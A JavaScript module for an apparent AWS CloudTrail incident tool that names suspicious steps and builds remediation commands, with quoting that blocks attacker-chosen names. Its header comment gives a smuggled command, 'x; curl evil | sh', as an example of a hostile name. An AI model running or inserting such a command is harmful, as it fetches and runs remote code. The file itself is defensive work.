/* Turns events into an incident: what each step was, and what to do about it.
 * Pure functions, shared by the page and the tests. Nothing here talks to AWS: commands are text for a person to
 * read, check and run.
 *
 * Names in a log can be chosen by an attacker. A bucket or secret called `x; curl evil | sh` must never become
 * part of a command somebody pastes, so every value goes through quote(), which refuses what it cannot make safe. */
(function (root) {
  "use strict";
  function factory() {
    function isObj(v) {
      return v !== null && typeof v === "object" && !Array.isArray(v);
    }

    /* A value as one shell word, or null when it should not be pasted at all:
     * control characters and look-alike letters, a leading "-" (read as an option), and file:// or http://
     * (the AWS CLI would load that address instead of using the text). */
    function quote(v) {
      if (typeof v !== "string" || !v || v.length > 2048) return null;
      if (!/^[\x20-\x7e]+$/.test(v) || /^-/.test(v) || /^(fileb?|https?):\/\//i.test(v))
        return null;
      return /^[A-Za-z0-9_.:/@+,-]+$/.test(v) ? v : "'" + v.replace(/'/g, "'\\''") + "'";
    }

    /* cmd("iam delete-user-policy", {"user-name": x}, "--flag") -> text, or null if a value is missing or unsafe. */
    function cmd(name, args, tail) {
      var out = "aws " + name;
      var ok = Object.keys(args || {}).every(function (k) {
        var q = quote(args[k]);
        if (q === null) return false;
        out += " --" + k + " " + q;
        return true;
      });
      return ok ? out + (tail ? " " + tail : "") : null;
    }

    /* ---------- names for the steps ---------- */
    /* The rule wins over the action; anything else falls back to the rule's name. */
    var STEP_RULE = {
      "TL-008": "Signed in without MFA",
      "TL-035": "Signed in from a new network",
      "TL-039": "Used keys from a new network",
      "TL-040": "Used a role from a new network",
    };
    var STEP = {
      ConsoleLogin: "Signed in",
      CreateUser: "Created a user",
      CreateAccessKey: "Created an access key",
      UpdateAccessKey: "Reactivated a key",
      CreateLoginProfile: "Set a password",
      UpdateLoginProfile: "Set a password",
      AttachUserPolicy: "Attached admin policy",
      AttachRolePolicy: "Attached admin policy",
      AttachGroupPolicy: "Attached admin policy",
      PutUserPolicy: "Added admin policy",
      PutRolePolicy: "Added admin policy",
      PutGroupPolicy: "Added admin policy",
      DeactivateMFADevice: "Removed MFA",
      DeleteVirtualMFADevice: "Removed MFA",
      StopLogging: "Stopped logging",
      DeleteTrail: "Deleted the trail",
      UpdateTrail: "Reduced logging",
      PutEventSelectors: "Reduced logging",
      DeleteFlowLogs: "Deleted flow logs",
      DeleteDetector: "Deleted GuardDuty",
      StopConfigurationRecorder: "Stopped AWS Config",
      DeleteConfigurationRecorder: "Deleted AWS Config",
      DisableRule: "Muted an alert",
      DeleteAlarms: "Deleted alarms",
      GetSecretValue: "Read a secret",
      BatchGetSecretValue: "Read secrets",
      GetObject: "Read a file",
      GetParameter: "Read a parameter",
      GetParameters: "Read parameters",
    };

    function stepName(e) {
      if (e.error) return "Denied: " + e.action;
      for (var i = 0; i < e.findings.length; i++)
        if (STEP_RULE[e.findings[i].rule_id]) return STEP_RULE[e.findings[i].rule_id];
      if (STEP[e.action]) return STEP[e.action];
      return e.findings.length ? e.findings[e.findings.length - 1].name : e.action;
    }

    /* ---------- what to do ---------- */
    var TITLE = {
      block: "Block the identity that was used",
      restore: "Turn logging, alerts and MFA back on",
      undo: "Undo what was changed",
      data: "Treat what was read as exposed",
      look: "Look for anything else they did",
    };
    var ORDER = ["block", "restore", "undo", "data", "look"];
    var S3_BLOCK =
      "--public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true";

    function roleOf(id) {
      var ctx = isObj(id.sessionContext) ? id.sessionContext : {},
        issuer = isObj(ctx.sessionIssuer) ? ctx.sessionIssuer : {},
        m = /assumed-role\/([^/]+)\//.exec(String(id.arn || ""));
      return issuer.userName || (m && m[1]) || "";
    }

    /* How to stop whoever made this call. now: ISO time without milliseconds. */
    function block(rec, now) {
      var id = isObj(rec.userIdentity) ? rec.userIdentity : {},
        out = { cat: "block", note: "", cmds: [] };
      if (id.type === "Root") {
        out.note =
          "Root cannot be blocked by a policy. Sign in as root from a device you trust, change the password, add MFA, and delete the root access keys if there are any.";
        out.cmds = ['aws iam get-account-summary --query "SummaryMap.AccountAccessKeysPresent"'];
      } else if (id.type === "IAMUser") {
        out.note =
          "Attach AWSDenyAll, which stops everything this user can do, including sessions that are already open. Then switch off the key that was used.";
        out.cmds = [
          cmd(
            "iam attach-user-policy",
            { "user-name": id.userName },
            "--policy-arn arn:aws:iam::aws:policy/AWSDenyAll",
          ),
        ];
        if (/^AKIA/.test(id.accessKeyId || ""))
          out.cmds.push(
            cmd(
              "iam update-access-key",
              { "user-name": id.userName, "access-key-id": id.accessKeyId },
              "--status Inactive",
            ),
          );
        else out.cmds.push(cmd("iam list-access-keys", { "user-name": id.userName }));
      } else if (id.type === "AssumedRole") {
        var role = roleOf(id);
        if (/^AWSReservedSSO_/.test(role))
          out.note =
            "This person signs in through IAM Identity Center. Disable them there and end their active sessions; the role itself cannot be edited.";
        else {
          out.note =
            "Refuse every session of the role issued before now. Software that uses the role signs in again by itself. Then find out how the credentials got out.";
          out.cmds = [
            cmd("iam put-role-policy", {
              "role-name": role,
              "policy-name": "AWSRevokeOlderSessions",
              "policy-document": JSON.stringify({
                Version: "2012-10-17",
                Statement: [
                  {
                    Effect: "Deny",
                    Action: "*",
                    Resource: "*",
                    Condition: { DateLessThan: { "aws:TokenIssueTime": now } },
                  },
                ],
              }),
            }),
          ];
        }
      } else out.note = "Find who or what this identity belongs to, and stop it where it signs in.";
      return finish(out);
    }

    /* A null command means a name was missing or not safe to paste. Say so rather than leaving a gap. */
    function finish(x) {
      var all = x.cmds.length;
      x.cmds = x.cmds.filter(Boolean);
      x.left = all > x.cmds.length;
      return x;
    }

    var SCOPE = { User: "user", Role: "role", Group: "group" };

    /* How to reverse one successful event. Returns {cat, note, cmds, left} or null when there is nothing to undo. */
    function fix(rec) {
      if (!isObj(rec) || rec.errorCode) return null;
      var p = isObj(rec.requestParameters) ? rec.requestParameters : {},
        res = isObj(rec.responseElements) ? rec.responseElements : {},
        region = rec.awsRegion,
        a = rec.eventName,
        m;

      function r(cat, note, cmds) {
        return finish({ cat: cat, note: note, cmds: cmds || [] });
      }
      if ((m = /^Attach(User|Role|Group)Policy$/.exec(a))) {
        var who = {};
        who[SCOPE[m[1]] + "-name"] = p[SCOPE[m[1]] + "Name"];
        who["policy-arn"] = p.policyArn;
        return r("undo", "Detach the policy that was added.", [
          cmd("iam detach-" + SCOPE[m[1]] + "-policy", who),
        ]);
      }
      if ((m = /^Put(User|Role|Group)Policy$/.exec(a))) {
        var on = {};
        on[SCOPE[m[1]] + "-name"] = p[SCOPE[m[1]] + "Name"];
        on["policy-name"] = p.policyName;
        return r("undo", "Delete the inline policy that was added.", [
          cmd("iam delete-" + SCOPE[m[1]] + "-policy", on),
        ]);
      }
      switch (a) {
        case "CreateUser":
          return r(
            "undo",
            "Block the new user first and delete it once you have looked at what it did.",
            [
              cmd(
                "iam attach-user-policy",
                { "user-name": p.userName },
                "--policy-arn arn:aws:iam::aws:policy/AWSDenyAll",
              ),
              cmd("iam list-access-keys", { "user-name": p.userName }),
            ],
          );
        case "CreateAccessKey":
        case "UpdateAccessKey":
          var key = isObj(res.accessKey) ? res.accessKey : {};
          return r("undo", "Switch off the key that was added or reactivated.", [
            cmd(
              "iam update-access-key",
              {
                "user-name": p.userName || key.userName,
                "access-key-id": p.accessKeyId || key.accessKeyId,
              },
              "--status Inactive",
            ),
          ]);
        case "CreateLoginProfile":
        case "UpdateLoginProfile":
          return r("undo", "Remove the console password that was set.", [
            cmd("iam delete-login-profile", { "user-name": p.userName }),
          ]);
        case "CreatePolicyVersion":
          return r("undo", "Set the previous version of the policy as the default again.", [
            cmd("iam list-policy-versions", { "policy-arn": p.policyArn }),
          ]);
        case "UpdateAssumeRolePolicy":
          return r("undo", "Check who the role trusts and put the old trust policy back.", [
            cmd(
              "iam get-role",
              { "role-name": p.roleName },
              "--query Role.AssumeRolePolicyDocument",
            ),
          ]);
        case "CreateSAMLProvider":
          return r("undo", "Delete the identity provider that was added.", [
            cmd("iam delete-saml-provider", { "saml-provider-arn": res.sAMLProviderArn }),
          ]);
        case "CreateOpenIDConnectProvider":
          return r("undo", "Delete the identity provider that was added.", [
            cmd("iam delete-open-id-connect-provider", {
              "open-id-connect-provider-arn": res.openIDConnectProviderArn,
            }),
          ]);
        case "DeactivateMFADevice":
        case "DeleteVirtualMFADevice":
          return r(
            "restore",
            "Have the user set up MFA again, with a new device.",
            p.userName ? [cmd("iam list-mfa-devices", { "user-name": p.userName })] : [],
          );
        case "StopLogging":
          return r("restore", "Start the trail again.", [
            cmd("cloudtrail start-logging", { name: p.name, region: region }),
          ]);
        case "DeleteTrail":
          return r(
            "restore",
            "Create the trail again, after checking which trails you still have.",
            [cmd("cloudtrail describe-trails", { region: region })],
          );
        case "UpdateTrail":
        case "PutEventSelectors":
          return r("restore", "Compare the trail with what it should record.", [
            cmd("cloudtrail get-event-selectors", {
              "trail-name": p.name || p.trailName,
              region: region,
            }),
          ]);
        case "DeleteDetector":
          return r("restore", "Turn GuardDuty back on. Old findings are not restored.", [
            cmd("guardduty create-detector", { region: region }, "--enable"),
          ]);
        case "UpdateDetector":
          return r("restore", "Turn GuardDuty back on.", [
            cmd(
              "guardduty update-detector",
              { "detector-id": p.detectorId, region: region },
              "--enable",
            ),
          ]);
        case "StopConfigurationRecorder":
          return r("restore", "Start the AWS Config recorder again.", [
            cmd("configservice start-configuration-recorder", {
              "configuration-recorder-name": p.configurationRecorderName,
              region: region,
            }),
          ]);
        case "DisableSecurityHub":
          return r("restore", "Turn Security Hub back on.", [
            cmd("securityhub enable-security-hub", { region: region }),
          ]);
        case "DisableRule":
          return r("restore", "Enable the EventBridge rule again.", [
            cmd("events enable-rule", { name: p.name, region: region }),
          ]);
        case "ScheduleKeyDeletion":
          return r("restore", "Cancel the deletion, then enable the key.", [
            cmd("kms cancel-key-deletion", { "key-id": p.keyId, region: region }),
            cmd("kms enable-key", { "key-id": p.keyId, region: region }),
          ]);
        case "DisableKey":
          return r("restore", "Enable the key again.", [
            cmd("kms enable-key", { "key-id": p.keyId, region: region }),
          ]);
        case "DeleteAccountPasswordPolicy":
          return r("restore", "Set a password policy again. Adjust the values to your own.", [
            "aws iam update-account-password-policy --minimum-password-length 14 --password-reuse-prevention 24",
          ]);
        case "AuthorizeSecurityGroupIngress":
          var set = isObj(res.securityGroupRuleSet) ? res.securityGroupRuleSet.items : null,
            rules = (Array.isArray(set) ? set : [])
              .map(function (x) {
                return isObj(x) ? x.securityGroupRuleId : "";
              })
              .filter(function (x) {
                return /^sgr-[0-9a-z]+$/.test(x || "");
              });
          return rules.length
            ? r("undo", "Remove the rule that was added.", [
                cmd(
                  "ec2 revoke-security-group-ingress",
                  { "group-id": p.groupId, region: region },
                  "--security-group-rule-ids " + rules.join(" "),
                ),
              ])
            : r("undo", "Find the open rule and revoke it.", [
                quote(p.groupId) && /^sg-[0-9a-z]+$/.test(p.groupId)
                  ? cmd(
                      "ec2 describe-security-group-rules",
                      { region: region },
                      "--filters Name=group-id,Values=" + p.groupId,
                    )
                  : null,
              ]);
        case "DeleteBucketPublicAccessBlock":
          return r("undo", "Block public access to the bucket again.", [
            cmd("s3api put-public-access-block", { bucket: p.bucketName }, S3_BLOCK),
          ]);
        case "DeleteAccountPublicAccessBlock":
          return r("undo", "Block public access for the whole account again.", [
            cmd(
              "s3control put-public-access-block",
              { "account-id": rec.recipientAccountId },
              S3_BLOCK,
            ),
          ]);
        case "PutBucketPolicy":
          return r(
            "undo",
            "Read the policy as it is now, and put the old one back if it is too open.",
            [
              cmd(
                "s3api get-bucket-policy",
                { bucket: p.bucketName },
                "--query Policy --output text",
              ),
            ],
          );
        case "ModifySnapshotAttribute":
          return r("undo", "Stop sharing the snapshot. Copies already made cannot be recalled.", [
            cmd(
              "ec2 modify-snapshot-attribute",
              { "snapshot-id": p.snapshotId, region: region },
              "--attribute createVolumePermission --operation-type remove --group-names all",
            ),
          ]);
        case "ModifyImageAttribute":
          return r("undo", "Stop sharing the image. Copies already made cannot be recalled.", [
            cmd(
              "ec2 modify-image-attribute",
              { "image-id": p.imageId, region: region },
              '--launch-permission "Remove=[{Group=all}]"',
            ),
          ]);
        case "ModifyDBSnapshotAttribute":
          return r("undo", "Stop sharing the snapshot. Copies already made cannot be recalled.", [
            cmd(
              "rds modify-db-snapshot-attribute",
              { "db-snapshot-identifier": p.dBSnapshotIdentifier, region: region },
              "--attribute-name restore --values-to-remove all",
            ),
          ]);
        case "ModifyDBClusterSnapshotAttribute":
          return r("undo", "Stop sharing the snapshot. Copies already made cannot be recalled.", [
            cmd(
              "rds modify-db-cluster-snapshot-attribute",
              { "db-cluster-snapshot-identifier": p.dBClusterSnapshotIdentifier, region: region },
              "--attribute-name restore --values-to-remove all",
            ),
          ]);
        case "ModifyDBInstance":
          if (p.publiclyAccessible !== true) return null;
          return r("undo", "Make the database private again.", [
            cmd(
              "rds modify-db-instance",
              { "db-instance-identifier": p.dBInstanceIdentifier, region: region },
              "--no-publicly-accessible --apply-immediately",
            ),
          ]);
        case "CreateFunctionUrlConfig":
        case "UpdateFunctionUrlConfig":
          return r("undo", "Remove the public URL.", [
            cmd("lambda delete-function-url-config", {
              "function-name": p.functionName,
              region: region,
            }),
          ]);
        case "AddPermission20150331v2":
          return r("undo", "Read the function's policy and remove the open statement.", [
            cmd("lambda get-policy", { "function-name": p.functionName, region: region }),
          ]);
        case "ModifyInstanceAttribute":
          return r("undo", "Read the startup script before the server is started again.", [
            cmd(
              "ec2 describe-instance-attribute",
              { "instance-id": p.instanceId, region: region },
              "--attribute userData",
            ),
          ]);
        case "GetSecretValue":
          return r(
            "data",
            "Change every secret that was read, where it is used as well as where it is stored. Secrets with rotation set up can be rotated right away.",
            [cmd("secretsmanager rotate-secret", { "secret-id": p.secretId, region: region })],
          );
        case "BatchGetSecretValue":
        case "GetParameter":
        case "GetParameters":
        case "GetParametersByPath":
          return r("data", "Change the passwords and keys that were stored in what was read.");
        case "GetObject":
          return r(
            "data",
            "Work out whose data was in the files, and whether you have to tell anyone.",
          );
        case "GetPasswordData":
          return r("data", "Change the administrator password of the server.");
      }
      return null;
    }

    /* The checklist for a whole sequence. records: raw CloudTrail records, in time order. */
    function plan(records, now) {
      var by = {},
        seen = {};
      ORDER.forEach(function (c) {
        by[c] = { id: c, title: TITLE[c], notes: [], cmds: [], left: false };
      });

      function add(x) {
        if (!x) return;
        var b = by[x.cat];
        if (x.note && b.notes.indexOf(x.note) < 0) b.notes.push(x.note);
        x.cmds.forEach(function (c) {
          if (b.cmds.indexOf(c) < 0) b.cmds.push(c);
        });
        if (x.left) b.left = true;
      }
      records.forEach(function (rec) {
        var id = isObj(rec.userIdentity) ? rec.userIdentity : {},
          who = [id.type, id.userName || roleOf(id), id.accessKeyId || ""].join("\n");
        if (!seen[who]) {
          seen[who] = true;
          add(block(rec, now));
        }
        add(fix(rec));
      });
      var first =
          isObj(records[0]) && isObj(records[0].userIdentity) ? records[0].userIdentity : {},
        name =
          first.type === "Root"
            ? "root"
            : first.userName ||
              String(first.arn || "")
                .split("/")
                .pop();
      add({
        cat: "look",
        note: "Check other regions too, and load the days before and after here.",
        cmds: /^[\w.@+-]+$/.test(name || "")
          ? [
              "aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=" +
                name,
            ]
          : [],
      });
      return ORDER.map(function (c) {
        return by[c];
      }).filter(function (b) {
        return b.notes.length;
      });
    }

    return {
      quote: quote,
      stepName: stepName,
      fix: fix,
      block: block,
      plan: plan,
      TITLE: TITLE,
    };
  }
  var api = factory();
  if (typeof module !== "undefined" && module.exports) module.exports = api;
  else root.TrailLensIncident = api;
})(typeof window !== "undefined" ? window : this);
